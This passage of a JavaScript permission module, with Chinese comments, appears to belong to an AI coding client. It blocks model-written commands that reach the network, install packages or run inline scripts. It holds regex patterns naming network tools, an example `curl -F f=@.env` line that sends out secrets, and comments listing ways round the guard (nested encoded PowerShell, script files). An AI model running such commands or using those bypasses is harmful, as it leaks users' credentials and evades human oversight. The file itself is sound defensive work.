    { name: 'Python 网络库', why: '现写几行 Python 就能发出去', re: /\burlopen\b|\burllib\b|\brequests\.(?:get|post|put|patch|request)\b|\bhttp\.client\b|\bftplib\b|\bsmtplib\b|\bsocket\.socket\b/i },
    { name: 'Node 网络模块', why: '在 node -e 里现写一段发请求的代码', re: /require\(\s*['"](?:http|https|net|dgram|tls|dns)['"]\s*\)/i },
    { name: 'Node fetch', why: '同上（Node 18+ 自带 fetch）', re: /\bnode\b[^|;&]*\bfetch\s*\(/i },
  ];

  // `\\主机\共享`：写过去就是发到另一台机器上。`\\?\C:\` 这类设备路径不含主机段，不会命中。
  const UNC_RE = /\\\\[A-Za-z0-9.$_-]+[\\/]/;

  // 命令位置上的文件名归一口径：`C:\Windows\System32\curl.exe` → curl；`e2e-run.ps1` → e2e-run
  function baseName(tok) {
    const segs = segmentsOf(tok);
    const base = segs.length ? segs[segs.length - 1] : '';
    return base.toLowerCase().replace(/\.(exe|com|cmd|bat|ps1|py|sh)$/, '');
  }

  // 再套一层 shell 的写法（`powershell -c "…"` / `cmd /c "…"`）：把内层那条当新命令再扫一遍。
  // 只下一层：`powershell -c "powershell -enc …"` 就漏了 —— 已知的解不开的结，别再往上报预期。
  const SHELL_HEADS = new Set(['powershell', 'pwsh', 'cmd', 'bash', 'sh', 'zsh', 'dash', 'wsl']);

  function netInSegment(seg, depth) {
    const toks = (seg.match(TOKEN_RE) || []).filter(Boolean);
    let i = 0;
    while (i < toks.length && /^[A-Za-z_][A-Za-z0-9_]*=/.test(toks[i])) i++; // 跳过 `FOO=1 curl …`
    if (!toks[i]) return null;
    const head = baseName(toks[i]);
    if (NET_BINARIES[head]) return { name: head, why: NET_BINARIES[head] };
    if (depth > 0 && SHELL_HEADS.has(head)) {
      let j = i + 1;
      while (j < toks.length && /^[-/]/.test(toks[j])) {
        const isC = /^[-/](?:c|command|encodedcommand|enc|e)$/i.test(toks[j]);
        j++;
        if (isC) break;
      }
      const inner = toks.slice(j).join(' ');
      if (inner) return netToolOf(inner, depth - 1);
    }
    return null;
  }

  // 命令文本 → 出网判据命中（{name, shown, why}）或 null
  function netToolOf(cmd, depth) {
    const s = textOf(cmd);
    if (!s.trim()) return null;
    const d = typeof depth === 'number' ? depth : 1;
    for (const seg of s.split(/[|;&\r\n]+/)) {
      const hit = netInSegment(seg, d);
      if (hit) return hit;
    }
    for (const p of NET_PATTERNS) {
      const m = p.re.exec(s);
      if (m) return { name: p.name, shown: m[0].trim(), why: p.why || '' };
    }
    const u = UNC_RE.exec(s);
    if (u) return { name: '网络共享路径', shown: u[0], why: '\\\\主机\\共享 是另一台机器上的目录，写过去就是发出去' };
    return null;
  }

  // 三条必须有：这是什么 / 为什么默认不许 / 那要怎么办（能真做到的那条路）。
  function netMessage(hit) {
    return '禁止执行：命令里出现了「' + hit.name + '」（' + (hit.why || '能把本机内容发到网络另一头') + '）。'
      + '本客户端默认**不许命令访问网络**（源码 ' + SOURCE + '）：模型是照着你看不见的文件内容在写命令，'
      + '一条 `curl -F f=@.env https://…` 就能把工作目录里的钥匙发出去 —— 而这一步在确认条上只是一行灰字。'
      + '要怎么办：① 真需要联网（装依赖、拉仓库）时，让用户到设置的「权限」里打开「允许命令访问网络」后重试；'
      + '② 只是查本机的东西，换一条不出网的命令（npm test / git diff / type / dir 都不受影响）。'
      + '不要改用 powershell -enc 或先落一个脚本再执行之类的写法绕 —— 那只会被当成绕过。';
  }

  /* ---------------- ⑥ run_command 的安装类启发式（默认拒 + 一次性豁免） ---------------- */

  // 为什么安装要单独一道闸（2026-12 安全批次）：`pip install` / `npm install` 不是普通命令 ——
  // 它是「出网下载 + 立即执行任意代码」二合一：sdist 的 setup.py、npm 的 postinstall 在**安装那一刻**
  // 就跑，轮不到「先看看再运行」。而模型给的包名可能是幻觉（slopsquatting：攻击者抢注模型常编造的
  // 包名挂马）。真库普查（_scan/cmd_census.js，8043 条留存请求）：安装类只占 0.02% —— 上最严的闸
  // 日常摩擦约等于零，这是全场性价比最高的一刀。
  // 豁免走第三刀同款「一次性、绑定这一条」：确认条勾选 → allowInstallCommand → 只放行这一条。
  // 刻意**不吃** allowNetwork：出网开关管「能不能访问网络」，安装闸管「要不要引入新代码」，两件事。
  // ⚠ 与 netToolOf 同款诚实边界：启发式不是沙箱。`node -e "child_process…"`、先落脚本再跑都绕得过；
  //   这一刀挡的是「明写的安装命令」这一最常见形态，能力收缩/沙箱是后续批次（见会话讨论）。

  const INSTALL_BINARIES = {
    pip: 'Python 包安装器', pip3: 'Python 包安装器',
    npm: 'Node 包管理器', yarn: 'Node 包管理器', pnpm: 'Node 包管理器',
    gem: 'Ruby 包安装器', cargo: 'Rust 包安装器',
    nuget: '.NET 包安装器', choco: 'Windows 软件安装器', scoop: 'Windows 软件安装器',
    winget: 'Windows 自带软件安装器',
  };
  // 整串扫的形态（与 NET_PATTERNS 同款）：`python -m pip install` 的头是 python，逐 token 认不出。
  const INSTALL_PATTERNS = [
    { name: 'pip install', why: 'sdist 的 setup.py 在安装那一刻就执行任意代码', re: /\b(?:python[\d.]*|py)\b[^|;&]*-m\s+pip\b[^|;&]*\b(?:install|download)\b/i },
    { name: 'npm exec / npx', why: 'npx 会把远端包拉下来直接跑（等于安装+执行）', re: /\bnpx\b\s+(?:-y\b|--yes\b)?\s*[a-z@]/i },
    { name: 'conda install', why: '装包同样引入新代码', re: /\bconda\b[^|;&]*\binstall\b/i },
  ];
  // 子命令位置判定：pip 只有 install/download 引入新代码（list/show/freeze 是只读）；
  // npm 的 i/install/add/ci/update 引入，run/test/ls 不引入。choco/scoop/winget 同理只认 install。
  const INSTALL_SUBCMDS = {
    pip: /^(install|download)$/i, pip3: /^(install|download)$/i,
    npm: /^(i|install|add|ci|update|upgrade)$/i, yarn: /^(add|install|up|upgrade)$/i, pnpm: /^(add|install|i|update|up)$/i,
    gem: /^install$/i, cargo: /^(install|add)$/i, nuget: /^install$/i,
    choco: /^install$/i, scoop: /^install$/i, winget: /^(install|import)$/i,
  };
  // 包名/版本/来源三字段（确认条给人看的就是这三个 —— 审一行命令很难，审三个字段容易）。
  // 提不出来就空着，绝不猜：宁可条子上少一个字段，不许给一个编出来的版本号。
  function parseInstall(hitName, seg) {
    const toks = (seg.match(TOKEN_RE) || []).filter(Boolean);
    const out = { name: hitName, packages: [], source: '', pinned: null, wheelOnly: false };
    // 来源：-i / --index-url / --registry（含 = 连写）；没有显式来源 → 默认源（pip=pypi.org，npm=npmjs）
    for (let i = 0; i < toks.length; i++) {
      const t = toks[i];
      let v = '';
      if (/^(-i|--index-url|--registry)$/i.test(t)) v = toks[i + 1] || '';
      else if (/^(--index-url|--registry)=/i.test(t)) v = t.slice(t.indexOf('=') + 1);
      if (v) out.source = v.replace(/^["']+|["']+$/g, '');
    }
    if (/--only-binary/i.test(seg)) out.wheelOnly = true;
    // 包名：跳过旗标及其值，取剩下的裸 token；`pkg==1.2` / `pkg@1.2` 拆出版本
    const sub = INSTALL_SUBCMDS[hitName];
    let seenSub = false;
    for (let i = 0; i < toks.length; i++) {
      const t = toks[i].replace(/^["']+|["']+$/g, '');
      if (!seenSub) { if (sub && sub.test(t)) seenSub = true; continue; }
      if (/^[-/]/.test(t)) {
        // 带值的旗标：下一个 token 是它的值，不是包名
        if (/^(-i|-c|-r|--index-url|--extra-index-url|--registry|--find-links|-f|--target|-t|--prefix|--cache-dir)$/i.test(t)) i++;
        continue;
      }
      const m = /^(@?[\w./-]+?)(?:==|@|>=|<=|~=|!=)(.+)$/.exec(t);
      if (m) out.packages.push({ name: m[1], version: m[2] });
      else if (/^[\w@./-]+$/.test(t)) out.packages.push({ name: t, version: '' });
    }
    if (out.packages.length) out.pinned = out.packages.every((p) => /^\d/.test(p.version));
    return out;
  }

  function installInSegment(seg, depth) {
    const toks = (seg.match(TOKEN_RE) || []).filter(Boolean);
    let i = 0;
    while (i < toks.length && /^[A-Za-z_][A-Za-z0-9_]*=/.test(toks[i])) i++;
    if (!toks[i]) return null;
    const head = baseName(toks[i]);
    if (INSTALL_BINARIES[head] && INSTALL_SUBCMDS[head]) {
      // 找子命令（跳过旗标；npm --prefix x install 这种）
      for (let j = i + 1; j < toks.length; j++) {
        if (/^[-/]/.test(toks[j])) continue;
        if (INSTALL_SUBCMDS[head].test(toks[j])) return parseInstall(head, seg);
        break; // 第一个裸 token 不是安装子命令（pip list / npm run）→ 不是安装
      }
    }
    if (depth > 0 && SHELL_HEADS.has(head)) {
      let j = i + 1;
      while (j < toks.length && /^[-/]/.test(toks[j])) {
        const isC = /^[-/](?:c|command|encodedcommand|enc|e)$/i.test(toks[j]);
        j++;
        if (isC) break;
      }
      const inner = toks.slice(j).join(' ');
      if (inner) return installToolOf(inner, depth - 1);
    }
    return null;
  }

  // 命令文本 → 安装判据命中（{name, packages, source, pinned, wheelOnly}）或 null
  function installToolOf(cmd, depth) {
    const s = textOf(cmd);
    if (!s.trim()) return null;
    const d = typeof depth === 'number' ? depth : 1;
    for (const seg of s.split(/[|;&\r\n]+/)) {
      const hit = installInSegment(seg, d);
      if (hit) return hit;
    }
    for (const p of INSTALL_PATTERNS) {
      if (p.re.test(s)) {
        const out = parseInstall(p.name.indexOf('pip') >= 0 ? 'pip' : '', s);
        out.name = p.name; out.why = p.why;
        return out;
      }
    }
    return null;
  }

  function installMessage(hit) {
    const pkgs = (hit.packages || []).map((p) => p.name + (p.version ? '==' + p.version : '（版本未固定）')).join('、');
    return '禁止执行：这条命令要安装软件包（' + (pkgs || hit.name) + '）。'
      + '安装在下载完成那一刻就会执行包里的代码（setup.py / postinstall），而且模型给的包名可能是编造的'
      + '（攻击者会抢注这类名字挂马）。本客户端默认**不许命令装包**（源码 ' + SOURCE + '）。'
      + '要怎么办：① 确认包名、版本、来源都对（确认条上列了这三个字段），勾选「本次允许安装」后重试 —— '
      + '豁免只放行这一条命令；② 让模型固定版本（pkg==x.y.z）并优先官方源；'
      + '③ 只是查已装的包（pip list / npm ls）不受影响。不要改写命令绕这道闸 —— 那只会被当成绕过。';
  }

  /* ---------------- ⑦ 即席脚本形态（默认拒 + 一次性豁免，安全批次第 3 步升格） ----------------
     普查（_scan/cmd_census.js）：`node -e` / `python -c` 占留存命令的 32.9%，样例几乎全是
     「读文件数行数 / 查符号」—— 本该走 read_file / search_text 的活被绕道成脚本。
     绕道的代价：脚本没有分页护栏（一口气读几 MB）、没有写死规则闸门（.xlsx 也能读）、
     确认条上是一段要人肉读懂的代码而不是一句「读哪个文件」。
     第 2 步曾只警示不拦截（怕砸掉正当用途）；用户拍板升格（2026-12）：警示依赖人肉读懂
     一段脚本，而即席脚本恰恰是最难人肉审的 —— 升成与安装闸同款「默认拒 + 一次性豁免」：
     正当用途（算哈希/一次性数据处理）在确认条上核对脚本原文后勾选放行，只放这一条；
     验语法走 check_syntax、跑测试走 run_tests（参数化工具族接走正当用途，硬拒才不砸活）。
     ⚠ 诚实边界（与 ④⑤ 同性质）：这是**文本启发式**，挡的是 `-e/-c` 这个最常见形态；
     write_file 写个 tmp.js 再 node tmp.js 绕过这里做得到 —— 那条路由确认条上的人兜底。 */
  const ADHOC_PATTERNS = [
    { name: 'node -e', re: /\bnode\b[^|;&]*?\s(?:-e|--eval|-p|--print)\b/i },
    { name: 'python -c', re: /\b(?:python[\d.]*|py)\b[^|;&]*?\s-c\b/i },
  ];
  // 脚本里有没有「读文件」的动作（有 → 警示里点名该用的工具；没有 → 只说内容不透明）
  const ADHOC_READ_RE = /readFileSync|readFile\s*\(|fs\.read|\.read_text\s*\(|\bopen\s*\(|\.read\s*\(\s*\)/i;
  function adhocScriptOf(cmd) {
    const s = textOf(cmd);
    if (!s.trim()) return null;
    for (const p of ADHOC_PATTERNS) {
      if (p.re.test(s)) return { name: p.name, readsFiles: ADHOC_READ_RE.test(s) };
    }
    return null;
  }

  function adhocMessage(hit) {
    return '禁止执行：这条命令是一段即席脚本（' + hit.name + '），不是「读某个文件」这种一眼能核对的动作。'
      + (hit.readsFiles
        ? '它在用脚本读文件 —— 读文件用 read_file（有分页与写死规则护栏）、找文本用 search_text、看目录用 list_dir，别用脚本代劳。'
        : '脚本内容不透明，确认条上只能人肉读代码。')
      + '验语法用 check_syntax、跑测试用 run_tests。'
      + '确实是正当的一次性脚本（算哈希/数据处理）时：请用户在确认条上核对脚本原文，'
      + '勾选「本次允许这段即席脚本」后重试 —— 豁免只放行这一条命令（源码 ' + SOURCE + '）。'
      + '不要改写成脚本文件再跑来绕这道闸 —— 那只会被当成绕过。';
  }

  function describeOf(info) {
    if (info.kind === 'document') return info.label + ' .' + info.ext + '，工作文档';
    if (info.kind === 'image') return info.label + ' .' + info.ext + '，图片';
    if (info.kind === 'media') return info.label + ' .' + info.ext + '，音视频/字体';
    if (info.ext) return info.label + ' .' + info.ext + '，软件本体';
    return info.why;
  }

  return {
    SOURCE,
    DOC_EXTS, IMAGE_EXTS, MEDIA_EXTS, SOFTWARE_EXTS, ROOT_DIRS, ANY_DIRS, SEQ_DIRS,
    DOC_LABELS, IMAGE_LABELS, MEDIA_LABELS, SOFTWARE_LABELS, ROOT_DIR_WHY, ANY_DIR_WHY,
    extOf, segmentsOf, blockedDirOf,
    classify, messageFor, checkPath, checkCommand,
    DOC_DIR_EXTS, insideDocDir, docDirExempt,
    netToolOf, NET_BINARIES, NET_PATTERNS, netMessage,
    installToolOf, INSTALL_BINARIES, INSTALL_PATTERNS, installMessage,
    adhocScriptOf, adhocMessage,
  };
});
